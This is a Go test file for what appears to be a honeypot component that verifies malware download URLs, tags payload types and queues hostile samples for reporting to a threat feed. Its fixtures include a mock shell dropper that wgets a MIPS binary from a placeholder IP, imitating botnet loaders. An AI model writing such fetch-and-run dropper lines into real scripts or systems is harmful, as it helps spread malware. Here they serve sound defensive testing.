package urlhaus

import (
	"context"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"slices"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/fetch"
)

type fakeFetcher struct {
	resp  *fetch.Response
	err   error
	calls int
}

func (f *fakeFetcher) Get(context.Context, string, string) (*fetch.Response, error) {
	f.calls++
	return f.resp, f.err
}

func TestVerify(t *testing.T) {
	script := []byte("#!/bin/sh\nwget http://198.51.100.7/mips\n")
	const src = "http://198.51.100.7/bins.sh"
	errDown := errors.New("connection refused")
	tests := []struct {
		name    string
		url     string
		final   string
		body    []byte
		code    int
		err     error
		want    string
		wantErr error
		fetches int
	}{
		{name: "live", url: src, final: src, body: script, code: 200, want: src, fetches: 1},
		{name: "redirected", url: "http://short.example/x", final: src, body: script, code: 200, want: src, fetches: 1},
		{name: "credentials and fragment", url: "http://u:p@198.51.100.7/bins.sh#a", final: src, body: script, code: 200, want: src, fetches: 1},
		{name: "changed payload", url: src, final: src, body: []byte("cleaned"), code: 200, wantErr: errMismatch, fetches: 1},
		{name: "down", url: src, err: errDown, wantErr: errDown, fetches: 1},
		{name: "ftp", url: "ftp://198.51.100.7/bins.sh", wantErr: errScheme},
		{name: "shared host", url: "https://GitHub.com/xmrig/xmrig", wantErr: errSharedHost},
		{name: "shared subdomain", url: "https://raw.githubusercontent.com/a/b", wantErr: errSharedHost},
		{
			name: "redirect to shared host", url: src, final: "https://github.com/a", body: script, code: 200,
			wantErr: errSharedHost, fetches: 1,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			f := &fakeFetcher{err: tt.err}
			if tt.err == nil {
				f.resp = &fetch.Response{URL: tt.final, Code: tt.code, Body: tt.body}
			}
			got, err := NewReporter(f).verify(t.Context(), candidate{url: tt.url, digest: sha256.Sum256(script)})
			if !errors.Is(err, tt.wantErr) {
				t.Fatalf("verify(%q) error = %v, want %v", tt.url, err, tt.wantErr)
			}
			if f.calls != tt.fetches {
				t.Errorf("verify(%q) fetched %d times, want %d", tt.url, f.calls, tt.fetches)
			}
			if err == nil && (got.url != tt.want || !slices.Equal(got.tags, []string{"script"})) {
				t.Errorf("verify(%q) = %+v, want url %q tagged script", tt.url, got, tt.want)
			}
		})
	}
}

func TestVerifyStatus(t *testing.T) {
	body := []byte("#!/bin/sh\n")
	f := &fakeFetcher{resp: &fetch.Response{URL: "http://198.51.100.7/x", Code: 404, Body: body}}
	if got, err := NewReporter(f).verify(t.Context(), candidate{url: "http://198.51.100.7/x", digest: sha256.Sum256(body)}); err == nil {
		t.Errorf("verify of a 404 = %+v, want error", got)
	}
}

func TestVerifyDuplicate(t *testing.T) {
	body := []byte("#!/bin/sh\n")
	c := candidate{url: "http://198.51.100.7/x", digest: sha256.Sum256(body)}
	f := &fakeFetcher{resp: &fetch.Response{URL: c.url, Code: 200, Body: body}}
	r := NewReporter(f)
	if _, err := r.verify(t.Context(), c); err != nil {
		t.Fatalf("first verify: %v", err)
	}
	if _, err := r.verify(t.Context(), c); !errors.Is(err, errDuplicate) {
		t.Errorf("second verify error = %v, want %v", err, errDuplicate)
	}
	if f.calls != 1 {
		t.Errorf("fetched %d times, want 1", f.calls)
	}
}

func TestEnqueue(t *testing.T) {
	digest := make([]byte, sha256.Size)
	tests := []struct {
		name, url, severity string
		digest              []byte
		want                int
	}{
		{"hostile", "http://198.51.100.7/x", "hostile", digest, 1},
		{"suspicious", "http://198.51.100.7/x", "suspicious", digest, 0},
		{"no verdict", "http://198.51.100.7/x", "", digest, 0},
		{"no source", "", "hostile", digest, 0},
		{"short digest", "http://198.51.100.7/x", "hostile", digest[:4], 0},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			r := NewReporter(&fakeFetcher{})
			r.Enqueue(tt.url, tt.digest, tt.severity)
			if got := len(r.queue); got != tt.want {
				t.Errorf("queued %d, want %d", got, tt.want)
			}
		})
	}
	r := NewReporter(&fakeFetcher{})
	for range queueSize + 1 { // must not block when full
		r.Enqueue("http://198.51.100.7/x", digest, "hostile")
	}
}

func TestTags(t *testing.T) {
	mipsel := make([]byte, 52)
	copy(mipsel, "\x7fELF\x01\x01\x01")
	binary.LittleEndian.PutUint16(mipsel[16:], 2)  // ET_EXEC
	binary.LittleEndian.PutUint16(mipsel[18:], 8)  // EM_MIPS
	binary.LittleEndian.PutUint32(mipsel[20:], 1)  // EV_CURRENT
	binary.LittleEndian.PutUint16(mipsel[40:], 52) // e_ehsize
	tests := []struct {
		name string
		data []byte
		want []string
	}{
		{"mipsel", mipsel, []string{"elf", "mipsel"}},
		{"damaged elf", []byte("\x7fELF"), []string{"elf"}},
		{"exe", []byte("MZ\x90"), []string{"exe"}},
		{"other", []byte("hello"), nil},
	}
	for _, tt := range tests {
		if got := tags(tt.data); !slices.Equal(got, tt.want) {
			t.Errorf("tags(%s) = %q, want %q", tt.name, got, tt.want)
		}
	}
}
